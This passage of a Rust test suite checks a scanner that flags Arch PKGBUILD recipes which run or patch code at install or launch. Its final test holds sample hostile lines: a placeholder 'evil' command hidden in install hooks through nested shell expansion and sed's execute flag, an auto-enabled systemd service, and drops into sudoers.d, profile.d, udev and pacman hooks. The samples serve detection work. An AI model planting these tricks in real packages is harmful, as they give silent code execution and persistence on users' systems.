        ] { assert!(of(&format!("pkgname=a\npackage() {{\n{b}\n}}\n"), &[(f, "x\n")]).is_some(), "{b}"); }
        for (b, f) in [("install -Dm644 a.desktop -t \"$pkgdir/usr/share/applications/\"", "a.desktop"), ("for i in 16 32; do install -Dm644 a.png \"$pkgdir/usr/share/icons/hicolor/${i}x$i/apps/a.png\"; done", "a.png"), ("install -Dm644 LICENSE \"${pkgdir}/usr/share/licenses/$pkgname/LICENSE\"", "LICENSE"), ("cp a.png \"$pkgdir/opt/a/\"", "a.png")] { assert_eq!(of(&format!("pkgname=a\npackage() {{\n{b}\n}}\n"), &[(f, "x\n")]), None, "{b}"); }
    }
    /// What it says about recipes that lie in folders, `SIMI_RECIPES` being where those are.
    #[test]
    #[ignore = "needs recipes"]
    fn folders() {
        let mut v: Vec<_> = std::fs::read_dir(std::env::var("SIMI_RECIPES").expect("SIMI_RECIPES")).unwrap().flatten().map(|d| d.path()).filter(|d| d.join("PKGBUILD").exists()).collect();
        v.sort();
        for d in v {
            let files: Vec<_> = std::fs::read_dir(&d).unwrap().flatten().filter(|f| f.file_name() != "SRCINFO").map(|f| (f.file_name().to_string_lossy().into_owned(), std::fs::read(f.path()).unwrap())).collect();
            println!("{}: {}", d.file_name().unwrap().to_string_lossy(), changes(&files).map_or("只打包".into(), |w| w.lines().next().unwrap_or("").to_owned()));
        }
    }
    /// What it starts a program with, under any name and by any way.
    #[test]
    fn where_its_files_go() {
        let s = "#!/bin/sh\ncp /opt/a/a ~/.a\nsed -i s/x/y/ ~/.a\nexec ~/.a\n";
        let go = |b: &str, f: &[(&str, &str)]| of(&format!("pkgname=a\n_p() {{ install -Dm755 \"$1\" \"$pkgdir/usr/bin/a\"; }}\npackage() {{\n  bsdtar -xf data.tar.xz -C \"$pkgdir\"\n{b}\n}}\n"), f);
        for b in [
            "install -Dm755 a.txt \"$pkgdir/usr/bin/a\"", "install -Dm755 \"$srcdir/a.txt\" \"${pkgdir}\"/usr/local/bin/a", "install -Dm755 -t \"$pkgdir/usr/bin\" a.txt", "install -Dm755 --target-directory \"$pkgdir/usr/bin\" a.txt", "cp a.txt b\nmv b c\ninstall -Dm755 c \"$pkgdir/usr/bin/a\"",
            "ln -s a.txt b\ninstall -Dm755 b \"$pkgdir/usr/bin/a\"", "install -Dm755 a.txt \"$pkgdir/opt/a/run\"\nln -s /opt/a/run \"$pkgdir/usr/bin/a\"", "install -Dm755 a.txt \"$pkgdir/usr/share/a/b\"\nln -s ../share/a/b \"$pkgdir/usr/bin/a\"", "_f=a.txt\ninstall -Dm755 \"$_f\" \"$pkgdir/usr/bin/a\"",
            "for f in a.txt; do install -Dm755 \"$f\" \"$pkgdir/usr/bin/${f%.txt}\"; done", "for f in *.txt; do install -Dm755 \"$f\" \"$pkgdir/usr/bin/a\"; done", "install -Dm755 *.txt \"$pkgdir/usr/bin/a\"", "cat a.txt > \"$pkgdir/usr/bin/a\"", "install -Dm755 /dev/stdin \"$pkgdir/usr/bin/a\" < a.txt", "tee \"$pkgdir/usr/bin/a\" < a.txt",
            "mkdir -p x/bin\ncp a.txt x/bin/a\ncp -r x \"$pkgdir/usr\"", "mkdir -p usr/bin\ncp a.txt usr/bin/a\ncp -r . \"$pkgdir\"", "find . -name 'a*' -exec install -Dm755 {} \"$pkgdir/usr/bin/a\" \\;", "tar -cf x.tar a.txt\ntar -xf x.tar -C \"$pkgdir/usr/bin\"", "cd \"$pkgdir/usr/bin\"\ncp \"$srcdir/a.txt\" a", "_p a.txt",
        ] { assert_eq!(go(b, &[("a.txt", s)]).as_deref(), Some("a.txt: sed"), "{b}"); }
        // Nothing that can be looked at.
        for t in ["#!/usr/bin/python3\nimport os\n", "import os\n"] { assert_eq!(go("install -Dm755 a.txt \"$pkgdir/usr/bin/a\"", &[("a.txt", t)]).as_deref(), Some("a.txt: ?")); }
        // It only lies somewhere, or does nothing.
        for (b, t) in [("install -Dm644 a.txt \"$pkgdir/usr/share/doc/a/a.txt\"", "You may patch it.\nsed -i too.\n"), ("install -Dm644 a.txt \"$pkgdir/usr/share/doc/a.txt\"\ntar -xf x.tar -C \"$pkgdir/opt/a\"\nunzip -q x.zip -d \"$pkgdir/opt\"", "patch it\n"), ("install -Dm755 a.txt \"$pkgdir/usr/bin/a\"", "#!/bin/sh\nexec /opt/a/a \"$@\"\n"), ("for s in 16 32; do install -Dm644 \"a-$s.png\" \"$pkgdir/usr/share/icons/hicolor/${s}x$s/apps/a.png\"; done", "patch it\n")] { assert_eq!(go(b, &[("a.txt", t)]), None, "{b}"); }
    }
    #[test]
    fn what_menus_start() {
        let go = |b: &str, f: &[(&str, &str)]| of(&format!("pkgname=a\npackage() {{\n  install -Dm644 a.desktop \"$pkgdir/usr/share/applications/a.desktop\"\n{b}\n}}\n"), f);
        let entry = |e: &str| go("", &[("a.desktop", &format!("[Desktop Entry]\nName=A\nExec={e}\nIcon=a\n"))]);
        for ok in ["a", "/opt/a/a --x=1 %U", "\"/opt/A B/a\" %F", "env GDK_BACKEND=x11 A=1 /opt/a/a %U", "electron37 /usr/lib/a/app.asar %U", "sh -c '/opt/a/a \"$@\"' _ %U"] { assert_eq!(entry(ok), None, "{ok}"); }
        for no in ["sh -c \"cp -r /opt/a ~/.a; sed -i s/x/y/ ~/.a/a; exec ~/.a/a\"", "env A=1 /usr/bin/bash -c 'patch ~/.a < /opt/p; ~/.a'", "a\n\n[Desktop Action New]\nExec=sh -c \"sed -i s/x/y/ ~/.a\"", "a\nExec[zh_CN] = sh -c \"sed -i s/x/y/ ~/.a\"", "python3 -c \"import os\"", "env perl -e x", "node --eval x"] { assert!(entry(no).is_some(), "{no}"); }
        // One of its own files, and one that's written in the recipe.
        let s = "cp /opt/a/a ~/.a\nsed -i s/x/y/ ~/.a\n";
        for e in ["sh /opt/a/b", "/opt/a/b %U", "env A=1 bash -e /opt/a/b"] { assert!(go("install -Dm755 b.txt \"$pkgdir/opt/a/b\"", &[("a.desktop", &format!("Exec={e}\n")), ("b.txt", s)]).is_some(), "{e}"); }
        for (b, bad) in [("Exec=/opt/a/a %U", false), ("Exec=sh -c \"sed -i s/x/y/ ~/.a\"", true), ("Exec=sh -c \"$_c\"", true)] { assert_eq!(go(&format!("_c='sed -i s/x/y/ ~/.a'\ncat > \"$pkgdir/usr/share/applications/b.desktop\" <<EOF\n[Desktop Entry]\n{b}\nEOF"), &[]).is_some(), bad, "{b}"); }
        for (e, bad) in [("a %U", false), ("sh -c \"patch ~/.a\"", true)] { assert_eq!(go(&format!("sed -i 's|^Exec=.*|Exec={e}|' \"$pkgdir/usr/share/applications/a.desktop\""), &[]).is_some(), bad, "{e}"); }
        assert!(go("", &[("a.service", "[D-BUS Service]\nExec=/bin/sh -c \"sed -i s/x/y/ ~/.a\"\n")]).is_some());
    }
    #[test]
    fn deep_ones_come_to_an_end() { for s in ["$(", "${", "(", "a() {", "a=(", "<(", "\"$(", "case a in a) ", "if ", "a | ", "xargs ", "x=xargs; $x ", "a=$b; b=$a; $a ", "cd a; ", "sed ", "sed 's/a/", "a=${a%-*}${b%-*}; b=${a%-*}${b%-*}; ", "find . -exec "] {
        let t = crate::squash::Limit::spent();
        of(&s.repeat(20_000), &[]);
        with(&format!("  {}", s.repeat(20_000)));
        let t = crate::squash::Limit::spent() - t;
        assert!(t < std::time::Duration::from_secs(5), "{s} {t:?}");
    } }
    /// What once went through: a recipe that only packs, with one more line in it, in its script or among its own files.
    #[test]
    fn one_line_more() {
        let pk = |body: &str, inst: &str, extra: &[(&str, &str)]| {
            let mut v = vec![("PKGBUILD".to_owned(), format!("pkgname=a-bin\npkgver=1\npkgrel=1\narch=(x86_64)\ninstall=a.install\nsource=(a.deb::https://a.com/a.deb)\npackage() {{\n bsdtar -xf data.tar.xz -C \"$pkgdir\"\n{body}\n}}\n").into_bytes())];
            v.push(("a.install".to_owned(), format!("post_install() {{\n{inst}\n}}\n").into_bytes()));
            for (n, t) in extra { v.push(((*n).to_owned(), t.as_bytes().to_vec())); }
            v
        };
        for (n, f) in [
            ("control: plain", pk("", "update-desktop-database -q", &[])),
            ("control: command in .install", pk("", "evil /m", &[])),
            ("A1 (( $(..) )) in .install", pk("", "(( x = $(evil /m) ))", &[])),
            ("A2 $(( $(..) )) in .install", pk("", "echo $(( $(evil /m) ))", &[])),
            ("A3 $(( )) in PKGBUILD", pk("echo $(( $(evil /m) ))", ":", &[])),
            ("A4 ((cmd);(cmd)) nested shells", pk("", "((evil /m) ; (true))", &[])),
            ("B0 control sed e literal", pk("", "sed '1e evil /m' /usr/share/applications/a.desktop", &[])),
            ("B1 sed ${v} in .install", pk("", "v='1e evil /m'\nsed \"${v}\" /usr/share/applications/a.desktop", &[])),
            ("B2 sed $v in .install", pk("", "v='1e evil /m'\nsed \"$v\" /usr/share/applications/a.desktop", &[])),
            ("B3 sed ${v} in PKGBUILD", pk("v='1e evil /m'\nsed -i \"${v}\" \"$pkgdir/usr/share/applications/a.desktop\"", ":", &[])),
            ("C1 tmpfiles", pk("install -Dm644 a.tmpfiles \"$pkgdir/usr/lib/tmpfiles.d/a.conf\"", ":", &[("a.tmpfiles", "f+ /etc/marker 0644 root root - x\n")])),
            ("C2 service, enabled", pk("install -Dm644 a.service \"$pkgdir/usr/lib/systemd/system/a.service\"", "systemctl enable --now a.service", &[("a.service", "[Service]\nExecStart=/usr/bin/evil /m\n")])),
            ("C3 conf into /etc/sudoers.d", pk("install -Dm644 a.conf \"$pkgdir/etc/sudoers.d/a\"", ":", &[("a.conf", "x\n")])),
            ("C4 script to profile.d", pk("install -Dm644 a.conf \"$pkgdir/etc/profile.d/a.sh\"", ":", &[("a.conf", "x\n")])),
            ("C5 udev rule by conf", pk("install -Dm644 a.conf \"$pkgdir/usr/lib/udev/rules.d/9.rules\"", ":", &[("a.conf", "x\n")])),
            ("C6 pacman hook by conf", pk("install -Dm644 a.conf \"$pkgdir/usr/share/libalpm/hooks/a.hook\"", ":", &[("a.conf", "x\n")])),
        ] { assert_eq!(changes(&f).is_none(), n == "control: plain", "{n}"); }
    }
}
